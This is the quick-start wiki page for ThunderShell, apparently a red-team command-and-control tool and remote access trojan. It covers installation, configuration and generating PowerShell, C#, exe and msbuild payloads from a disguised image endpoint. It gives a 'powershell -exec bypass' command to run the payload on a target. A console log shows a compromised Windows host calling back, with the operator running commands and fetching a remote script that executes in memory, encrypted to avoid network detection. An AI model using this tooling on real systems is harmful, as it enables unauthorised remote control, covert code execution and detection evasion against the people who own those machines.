# Table Of Content

1. [Installation](https://github.com/Mr-Un1k0d3r/ThunderShell/wiki/Quick-Start#1-installation)
2. [Configuration](https://github.com/Mr-Un1k0d3r/ThunderShell/wiki/Quick-Start#2-configuration)
   * [HTTPS configuration](https://github.com/Mr-Un1k0d3r/ThunderShell/wiki/Quick-Start#https-configuration)
3. [Starting the server](https://github.com/Mr-Un1k0d3r/ThunderShell/wiki/Quick-Start#3-starting-the-server)
4. [Using ThunderShell](https://github.com/Mr-Un1k0d3r/ThunderShell/wiki/Quick-Start#4-using-thundershell)
   * [Generating payloads](https://github.com/Mr-Un1k0d3r/ThunderShell/wiki/Quick-Start#generating-payloads)
   * [Getting a shell](https://github.com/Mr-Un1k0d3r/ThunderShell/wiki/Quick-Start#getting-a-shell)
   * [Using the CLI](https://github.com/Mr-Un1k0d3r/ThunderShell/wiki/Quick-Start#using-the-cli)
   * [Using the web GUI](https://github.com/Mr-Un1k0d3r/ThunderShell/wiki/Quick-Start#using-the-web-gui)


## 1. Installation
Oneliner that will fetch ThunderShell and install it.

```
git clone https://github.com/Mr-Un1k0d3r/ThunderShell; cd ThunderShell; python3 ThunderShell.py default.json
```

ThunderShell will automatically download and install the needed packages upon the first initiation. If you are curious about what is being install here is the list:
```
apt install mono-mcs 
apt install python3-dev 
apt install python3-gevent 
apt install python3-flask 
apt install python3-pip 
apt install python3-redis 
apt install python3-tabulate 
apt install redis-server 
python3 -m pip install flask-socketio
```

## 2. Configuration
You will need to substitute the IP address in `default.json` with the IP address of your server.

```
{
    "aliases": {
        "myalias": ""
    },
    "callback-url": "http://192.168.1.5:8080",
    "cli-sync-delay": 5,
    "debug-mode": "off",
    "encryption-key": "PppEWCIgXbsepIwnuRIHtQLC",
    "gui-font-family": "\"Trebuchet MS\", Helvetica, sans-serif",
    "gui-font-size": "0.35cm",
    "gui-host": "192.168.1.5",
    "gui-https-cert-path": "cert.pem",
    "gui-https-enabled": "off",
    "gui-port": "13337",
    "http-default-404": "default.html",
    "http-download-path": "cat.png",
    "http-host": "192.168.1.5",
    "http-port": 8080,
    "http-profile": "profile.json",
    "http-server": "Microsoft-IIS/7.5",
    "https-cert-path": "cert.pem",
    "https-enabled": "off",
    "max-output-timeout": 5,
    "notify-email-password": "password",
    "notify-email-server": "smtp.gmail.com",
    "notify-email-server-port": 587,
    "notify-email-server-tls": "on",
    "notify-email-subject": "New Shell Callback",
    "notify-email-username": "",
    "notify-list": [
        "mr.un1k0d3r@gmail.com",
        ""
    ],
    "notify-new-shell": "off",
    "redis-host": "localhost",
    "redis-port": 6379,
    "server-password": "YaWNdpwplLwycqWQDCyruhAFsYjWjnBA"
}
```

The `server-password` and `encryption-key` are generated automatically after the first successful initiation.

### HTTPS configuration for the web GUI and C2

If `https-enabled` is `on`, `https-cert-path` must point to a PEM file with the structure below:
If `gui-https-enabled` is `on`, `gui-https-cert-path` must point to a PEM file with the structure below:
```
-----BEGIN RSA PRIVATE KEY-----
... (private key in base64 encoding) ...
-----END RSA PRIVATE KEY-----
-----BEGIN CERTIFICATE-----
... (certificate in base64 PEM encoding) ...
-----END CERTIFICATE-----
```

## 3. Starting the server

The server, including the web interface, are started from the CLI:

```
python3 ThunderShell.py default.json MrUn1k0d3r
```

`default.json` is the configuration file. `MrUn1k0d3r` is the username for the session. By default, the HTTP daemon and web GUI will be launched. It can also be started without the httpd daemon and the web GUI using the following switch `-nohttpd` and `-nogui` .

## 4. Using ThunderShell

### Generating payloads

Currently ThunderShell supports:

* `C#` as `cs`
* `C# exe` as `exe`
* `msbuild` as `msbuild`
* `powershell` as `ps`

Note that the default option is powershell or `ps`

ThunderShell generates payloads through the web interface. The endpoint is defined by the `http-download-path` variable.
To generate a payload simply browse to:
```
http://192.168.1.5:8080/cat.png
```

The endpoint supports several options that can be fetched using the following URL: `http://192.168.1.5:8443/cat.png/<type>/<delay>/`

`<type>` supports `msbuild`, `cs`, `ps` and `exe`. 
`<delay>` is the amount of sleep in milliseconds between each callback. Its default value is `10000` (10 seconds).

The endpoint is also responsible of setting the callback URL based on the `callback-url` defined in the configuration. 
You can have a proxy in front of your server that has a different URL.

### Getting a shell

There are several way of executing the RAT on the target. One simple example is to use powershell:

```
http://192.168.1.5:8080/cat.png/ps/
```

Once the file has been downloaded, execute it using the following command:

```
powershell -exec bypass import-module .\file.ps1
```

The executable can be downloaded directly.

```
http://192.168.1.5:8080/cat.png/exe/
```

The raw C# data can be downloaded and modified manually.
```
http://192.168.1.5:8080/cat.png/cs/
```

### Using the CLI
The example below executes Windows and PowerShell commmands directly without invoking `powershell.exe`. The `fetch` command is used to obfuscate the PowerShell script. The server will download the data from the link specified, encrypt it using an RC4 key then send it to the client. The client will then perform decryption and execute the code, while avoiding network detection.

```
python3 ThunderShell.py default.json MrUn1k0d3r

             .#"    =[ ThunderShell version 3.1.2 | RingZer0 Team ]=
           .##"
        .###"       __       __    _________    __            __
       ###P        ###|     ###|  ##########|  ###|          ###|
     d########"    ###|     ###|  ###|         ###|          ###|
     ****####"     ###|_____###|  ###|__       ###|          ###|
       .###"       ############|  ######|      ###|          ###|
      .##"         ###|     ###|  ###|         ###|          ###|
     .#"           ###|     ###|  ###|______   ###|_______   ###|_______
    ."             ###|     ###|  ##########|  ###########|  ###########|


        
[*] Current active CLI session UUID is b2aca334-f33e-409b-a44c-a999fdb2cb7b
[*] Web GUI Started: http://192.168.1.5:13337
[*] Web GUI Password: YaWNdpwplLwycqWQDCyruhAFsYjWjnBA
[*] Starting web server on 192.168.1.5 port 8080

(Main)>>> help

Help Menu

=========

Commands    Args                                  Descriptions
----------  ------------------------------------  --------------------------------------------------------------------------------------------
list        full                                  List all active shells
interact    id                                    Interact with a session
show        (password,key,error,http,event) rows  Show server password, encryption key, errors, http or events log (default number of rows 10)
kill        id                                    kill shell (clear db only)
os          command                               Execute command on the system (local)
purge       force                                 WARNING! Delete all the Redis DB
exit                                              Exit the application
help

(Main)>>>
[+] Registering new shell DESKTOP-2JKIANV DESKTOP-2JKIANV\admin
[+] New shell ID 12 GUID is nDCCYACFWYrU6LwM

(Main)>>> interact 12

(DESKTOP-2JKIANV DESKTOP-2JKIANV\admin)>>> help

Help Menu
=========
Commands    Args            Descriptions
----------  --------------  ------------------------------------------------------------
background                  Return to the main console
fetch                       In memory execution of a script and execute a command
exec        path/url, cmd   In memory execution of code (shellcode)
read        path/url        Read a file on the remote host
upload      remote path     Upload a file on the remote system
ps          path/url, path  List processes
inject      pid, command    Inject command into a target process (max length 4096)
alias       key, value      Create an alias to avoid typing the same thing over and over
delay       milliseconds    Update the callback delay
help                        show this help menu

List of built in aliases
------------------------
wmiexec                     Remote-WmiExecute utility
searchevent                 Search-EventForUser utility

List user defined aliases
--------------------------

(DESKTOP-2JKIANV DESKTOP-2JKIANV\admin)>>>

(DESKTOP-2JKIANV DESKTOP-2JKIANV\admin)>>> whoami

(DESKTOP-2JKIANV DESKTOP-2JKIANV\admin)>>>
[+] [(CLI)MrUn1k0d3r] Sending command: whoami

(DESKTOP-2JKIANV DESKTOP-2JKIANV\admin)>>>
[*] Command output:
desktop-2jkianv\admin


(DESKTOP-2JKIANV DESKTOP-2JKIANV\admin)>>> cmd.exe /c ver

(DESKTOP-2JKIANV DESKTOP-2JKIANV\admin)>>>
[+] [(CLI)MrUn1k0d3r] Sending command: cmd.exe /c ver

(DESKTOP-2JKIANV DESKTOP-2JKIANV\admin)>>>
[*] Command output:
Microsoft Windows [Version 10.0.16299.431]

(DESKTOP-2JKIANV DESKTOP-2JKIANV\admin)>>> $psversiontable

(DESKTOP-2JKIANV DESKTOP-2JKIANV\admin)>>>
[+] [(CLI)MrUn1k0d3r] Sending command: $psversiontable

(DESKTOP-2JKIANV DESKTOP-2JKIANV\admin)>>>
[*] Command output:
Name                           Value
----                           -----
PSVersion                      5.1.16299.431
PSEdition                      Desktop
PSCompatibleVersions           {1.0, 2.0, 3.0, 4.0...}
BuildVersion                   10.0.16299.431
CLRVersion                     4.0.30319.42000
WSManStackVersion              3.0
PSRemotingProtocolVersion      2.3
SerializationVersion           1.1.0.1

(DESKTOP-2JKIANV DESKTOP-2JKIANV\admin)>>> fetch https://raw.githubusercontent.com/Mr-Un1k0d3r/RedTeamPowershellScripts/master/scripts/Get-IEBookmarks.ps1 Get-IEBookmarks

[+] Fetching https://raw.githubusercontent.com/Mr-Un1k0d3r/RedTeamPowershellScripts/master/scripts/Get-IEBookmarks.ps1
[+] Executing Get-IEBookmarks

(DESKTOP-2JKIANV DESKTOP-2JKIANV\admin)>>>
[+] [(CLI)MrUn1k0d3r] Sending command: function Get-IEBookmarks {
        # Mr.Un1k0d3r - RingZer0 Team 2016
        # Get IE bookmarks URL

        BEGIN {
                $path = [Environment]::GetFolderPath('Favorites')
                Write-Output "[+] Bookmark are located in $($path)"
        }

        PROCESS {
                Get-ChildItem -Recurse $path -Include "*.url" | ForEach {
                                $data = Get-Content $_.fullname | Select-String -Pattern URL
                                Write-Output $data
                        }
        }

        END {
                Write-Output "[+] Process completed..."
        }
}
;Get-IEBookmarks

(DESKTOP-2JKIANV DESKTOP-2JKIANV\admin)>>>
[*] Command output:
[+] Bookmark are located in C:\Users\admin\Favorites

URL=http://go.microsoft.com/fwlink/p/?LinkId=255142
[+] Process completed...

(DESKTOP-2JKIANV DESKTOP-2JKIANV\admin)>>>
```

### Using the web GUI
Coming soon.

